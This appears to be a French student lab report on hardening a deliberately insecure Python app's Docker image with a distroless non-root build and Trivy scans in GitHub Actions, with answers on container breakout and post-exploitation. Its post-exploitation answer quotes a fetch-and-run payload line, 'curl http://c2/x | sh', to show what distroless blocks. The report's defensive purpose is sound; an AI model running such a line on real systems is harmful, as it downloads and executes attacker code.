# TP DevSecOps — Durcissement Dockerfile & Scan d'image conteneur (Trivy)

> Branche : `feature/container-hardening` — Projet : fork `python-insecure-app`
> Scanner : Trivy `0.77.0` (image mode) — Date du scan : 2026-12-11
> Mesures réelles effectuées en local avec Docker 29.8.0 (scan sur tarball `docker save` via `aquasecurity/trivy` pour contourner le *containerd image store*).

---

## 1. Fichiers livrés

| Fichier | Rôle |
|---|---|
| `Dockerfile.vulnerable` | Accumule volontairement les 3 erreurs critiques (root, outils d'attaque, image obèse). |
| `Dockerfile.hardened` | Multi-stage `python:3.13-slim-trixie` → `gcr.io/distroless/python3-debian13:nonroot`. |
| `.github/workflows/trivy-image.yml` | Build + scan Trivy de l'image à chaque `push`/`pull_request`. |
| `.dockerignore` (modifié) | Ajout de `!requirements.txt` (voir §2). |

### Note technique — `.dockerignore`
Le `.dockerignore` du dépôt excluait `*.txt`, ce qui **supprime `requirements.txt` du contexte de build** et fait échouer `COPY requirements.txt .` dans les deux Dockerfiles. Une exception `!requirements.txt` a été ajoutée pour que le build fonctionne (en local **et** dans la CI).

### Note technique — interpréteur du venv (correction du `Dockerfile.hardened`)
Le `python3` du venv est un **lien symbolique** vers `/usr/local/bin/python3.13` (layout python.org du *builder*). L'image distroless embarque son Python dans `/usr/bin`, donc le snippet « copier UNIQUEMENT le venv » produit un symlink mort et **l'ENTRYPOINT plante au démarrage**. Comme le fait déjà le `Dockerfile.distroless` du dépôt, on copie aussi l'interpréteur et `libpython`/stdlib depuis le *builder* :

```dockerfile
COPY --from=builder /usr/local/bin /usr/local/bin
COPY --from=builder /usr/local/lib /usr/local/lib
```

Ces répertoires ne contiennent **que Python** (aucun shell, ni `curl`/`wget`/`gcc`) : la propriété *distroless* est préservée. On retire en complément l'outillage de build (`pip`/`setuptools`/`wheel`) et les `site-packages` de base (qui embarquent des copies vendorisées de `urllib3`/`msgpack` et `setuptools`), **inutiles à l'exécution**, pour réduire la surface d'attaque.

### Note technique — architecture du workflow (piège `format: sarif` + exit-code)
En mode `format: sarif`, `aquasecurity/trivy-action` **ignore l'entrée `severity`** et scanne *toutes* les sévérités. Couplé à `exit-code: "1"`, le *quality gate* se déclenche alors aussi sur des CVE **MEDIUM/LOW corrigeables**, pas seulement `HIGH,CRITICAL` (symptôme réel observé en CI : SARIF = 0 HIGH/CRITICAL mais job ❌ à cause de 3 MEDIUM + 1 LOW). Le workflow est donc découpé en **étapes Trivy dédiées**, chacune avec un rôle unique :
1. **SARIF** (`exit-code: 0`) → upload dans l'onglet *Security* ;
2. **table** (`exit-code: 0`, `output: trivy-report.txt`) → rapport lisible ;
3. **Quality Gate** (`severity: HIGH,CRITICAL`, `ignore-unfixed: true`, `exit-code: 1`) → **seule étape bloquante** ;
4. **Publish to job summary** (`if: always()`) → injecte le rapport Trivy (« Report Summary ») dans l'onglet **Summary** du run via `$GITHUB_STEP_SUMMARY`, avec un titre ✅/❌ selon le résultat de la gate.

Résultat : un rapport Trivy lisible directement dans le résumé du job GitHub Actions, un upload SARIF propre, et une gate qui ne bloque **que** sur `HIGH,CRITICAL` corrigeable.

---

## 2. Tableau comparatif AVANT / APRÈS

| Critère | `python-insecure-app:vulnerable` | `python-insecure-app:hardened` |
|---|---|---|
| Image de base | `python:3.13` (complète) | `gcr.io/distroless/python3-debian13:nonroot` (multi-stage) |
| **Taille** | **1,78 Go** | **150 Mo** (≈ 12× plus petit) |
| **Utilisateur** | **`root` — UID 0** | **`nonroot` — UID 65532** |
| Shell `/bin/sh` | présent (`/usr/bin/sh`) | **absent** |
| `bash` / `curl` / `wget` | présents | absents |
| `gcc` / `nc` / `vim` / `apt` | présents | absents |
| **CVEs HIGH + CRITICAL (total)** | **502** | **43** |
| dont **CRITICAL** | **5** | **0** |
| dont **corrigeables** (quality gate `ignore-unfixed`) | **178** → gate ❌ | **5** brutes → **0** après exceptions `.trivyignore` documentées → gate ✅ |

> Vérifications brutes de l'image durcie : `uid=65532 gid=65532`, `import fastapi` OK (0.115.0).

### Preuve « absence de shell » (livrable)

Commande et sortie réelles sur l'image durcie :

```console
$ docker run --rm --entrypoint /bin/sh python-insecure-app:hardened
docker: Error response from daemon: failed to create task for container:
failed to create shim task: OCI runtime create failed: runc create failed:
unable to start container process: error during container init:
exec: "/bin/sh": stat /bin/sh: no such file or directory
```

À l'inverse, sur l'image vulnérable `which bash curl wget gcc nc` renvoie :
`/usr/bin/bash /usr/bin/curl /usr/bin/wget /usr/bin/gcc /usr/bin/nc` (utilisateur `root`).

---

## 3. État de la quality gate CI (résultat honnête)

- **Image vulnérable** : 178 CVEs HIGH/CRITICAL **corrigeables** → `trivy-image.yml` **ÉCHOUE (❌)**. Conforme à l'attendu de l'Étape 3.
- **Image durcie** : la masse de CVEs OS Debian de l'image complète **disparaît** (OS → 0 corrigeable), et **toutes les CRITICAL sont éliminées**. Il subsistait **5 HIGH corrigeables, toutes dans les dépendances applicatives Python** (`/opt/venv`), pas dans l'OS :

| Paquet | Installé | Corrigé en | CVE | Traitement |
|---|---|---|---|---|
| `urllib3` | 2.7.0 | 2.8.0 | CVE-2026-97687 / 97689 | exception `.trivyignore` (déjà en place, TP7) |
| `starlette` | 0.38.6 | 0.40.0 | CVE-2024-47874 | **exception `.trivyignore` documentée** (fix bloqué par le pin `fastapi`) |
| `starlette` | 0.38.6 | 1.1.0 | CVE-2026-48818 | **exception `.trivyignore` documentée** (fix en `starlette 1.x`) |
| `starlette` | 0.38.6 | 1.3.1 | CVE-2026-54283 | **exception `.trivyignore` documentée** (fix en `starlette 1.x`) |

**Décision retenue : exceptions `.trivyignore` documentées** (acceptation de risque, même méthode que le TP7 pour `urllib3`). `starlette` est tiré transitivement par `fastapi==0.115.0`, dont le *pin* (`starlette <0.39`) empêche d'installer les versions corrigées ; chaque exception porte une justification, des contrôles compensatoires (distroless non-root, limite de taille de requête au reverse-proxy, pas d'upload multipart exposé) et une **date d'expiration (2026-12-31)**.

Résultat du re-scan de l'image durcie **avec `.trivyignore` appliqué (= comportement exact de la CI)** :

```text
CRITICAL  fixable = 0
HIGH      fixable = 0
=> GATE (fixable HIGH+CRITICAL) = 0  ->  exit 0  ->  ✅ VERT
```

**Enseignement clé :** le durcissement de l'image (distroless, non-root, 12× plus petit, 0 OS-CVE corrigeable, 0 CRITICAL) élimine toute la surface **OS**, mais il **ne peut pas** faire disparaître les vulnérabilités des *dépendances applicatives* — c'est précisément le rôle du scan SCA (Trivy FS, TP7). La gate ne passe au vert qu'après **décision explicite d'acceptation de risque** sur les CVE applicatives résiduelles, tracée dans `.trivyignore`.

---

## 4. Réponses aux questions d'analyse

### Q1 — Privilèges `root` & *Container Breakout*

Les *namespaces* isolent la **vue** du conteneur (PID, réseau, montages), mais **l'UID est partagé avec l'hôte** : un process `root` (UID 0) dans le conteneur est le **même UID 0** côté noyau hôte. En cas de RCE (ex. injection de commande dans FastAPI), l'attaquant hérite immédiatement de `root` :

- il dispose de **toutes les *capabilities* Linux** par défaut (`CAP_SETUID`, `CAP_DAC_OVERRIDE`, `CAP_SYS_ADMIN` selon la conf), ce qui démultiplie les primitives d'exploitation ;
- une faille de *breakout* (vulnérabilité `runc`/noyau, montage `docker.sock`, `/proc` ou volume hôte mal configuré) le projette **directement en `root` sur l'hôte** — alors qu'un UID 65532 non privilégié devrait d'abord réussir une escalade locale ;
- il peut écrire partout dans le conteneur, installer des binaires, modifier la conf, désactiver des protections.

En non-root (UID 65532), la même RCE ne donne qu'un utilisateur **sans *capability*, sans droit d'écriture système** : le *blast radius* est réduit d'un ordre de grandeur. Combiné à `--read-only`, `--cap-drop=ALL` et `no-new-privileges`, c'est la défense en profondeur attendue.

### Q2 — Distroless & post-exploitation

Après compromission, un attaquant pratique le *Living-off-the-Land* : il utilise les binaires déjà présents. Sans `/bin/sh`/`bash`, **il ne peut pas obtenir de shell interactif** ni exécuter de script `sh -c`. Sans `curl`/`wget`, **pas de téléchargement** de malware/implant depuis son C2. Sans `gcc`/`apt`, **pas de compilation** d'exploit local ni d'installation d'outils. Sans `nc`, **pas de reverse-shell/pivot** trivial. La charge utile RCE qui « marche » sur une image complète (`curl http://c2/x | sh`) **échoue** sur distroless : il ne reste qu'un interpréteur Python restreint et le code applicatif. Cela ne rend pas l'exploitation impossible (un payload 100 % Python reste envisageable), mais **augmente massivement le coût** et casse les kits d'attaque génériques.

**Diagnostic Ops/SRE sans shell :**
- **Conteneurs de debug éphémères** : `kubectl debug` attache un conteneur jetable (image avec `busybox`/outils) partageant le *namespace* du pod, sans polluer l'image de prod.
- **Logs structurés** (JSON vers stdout → Loki/ELK) et **métriques Prometheus** (`/metrics`) : l'observabilité se fait **par l'extérieur**, pas par `exec` dans le conteneur.
- **Traces distribuées** (OpenTelemetry), *health/readiness probes*, et au besoin un profil `distroless:debug` (qui ajoute `busybox`) déployé temporairement.

### Q3 — Trivy FS (TP7) vs Trivy Image (TP9)

`trivy fs` lit le **code source du dépôt** : il analyse les manifestes de dépendances (`requirements.txt`, lockfiles), les IaC et les secrets. Il ignore **tout ce qui n'est pas dans le repo** mais finit dans l'image. `trivy image` analyse l'**artefact réellement déployé**, couche par couche, et révèle en plus :

- les **CVEs des paquets du système d'exploitation** de l'image de base (Debian/glibc, OpenSSL, zlib…) — c'est l'essentiel des **502 → 43** HIGH/CRITICAL de ce TP, invisible pour `trivy fs` ;
- les **dépendances injectées pendant le build** (`apt-get install`, outils, binaires `COPY`, paquets vendorisés) absentes du dépôt ;
- une **image de base obsolète** (`FROM python:3.13` figé = CVEs OS qui s'accumulent sans changement du code) ;
- les **mauvaises configurations d'image** (`USER root`, secrets dans les couches, ports).

Le dépôt peut être « propre » côté `trivy fs` et l'image déployée truffée de CVEs OS : **les deux scanners sont complémentaires**, d'où l'architecture « un workflow par scanner » (`trivy.yml` FS + `trivy-image.yml` Image).

---

## 5. Procédure de validation sur la Pull Request (à exécuter / capturer)

1. **Étape 3** — commit « baseline vulnérable » (`Dockerfile.vulnerable` + `trivy-image.yml` pointant dessus + fix `.dockerignore`) → PR vers `main` → job **Build & Scan Docker Image (Trivy)** ❌ (178 HIGH/CRIT corrigeables). *Capture d'écran ❌.*
2. **Étape 5** — commit « durcissement » (`Dockerfile.hardened`, `trivy-image.yml` pointant dessus, exceptions `starlette` dans `.trivyignore`, `git rm Dockerfile.vulnerable`) → la gate se relance et passe **✅ VERT** (0 HIGH/CRIT corrigeable). *Capture d'écran ✅.*

```bash
# Commit 1 (Etape 3 - baseline rouge)
git add Dockerfile.vulnerable .github/workflows/trivy-image.yml .dockerignore
git commit -m "ci: add trivy image scan workflow with vulnerable dockerfile baseline"
git push origin feature/container-hardening   # -> ouvrir la PR, observer le job ROUGE

# Commit 2 (Etape 5 - durcissement vert), apres bascule du workflow sur Dockerfile.hardened
git rm Dockerfile.vulnerable
git add Dockerfile.hardened .github/workflows/trivy-image.yml .trivyignore COMPTE-RENDU.md
git commit -m "fix(docker): harden container with multi-stage distroless non-root image"
git push origin feature/container-hardening   # -> le job repasse au VERT
```
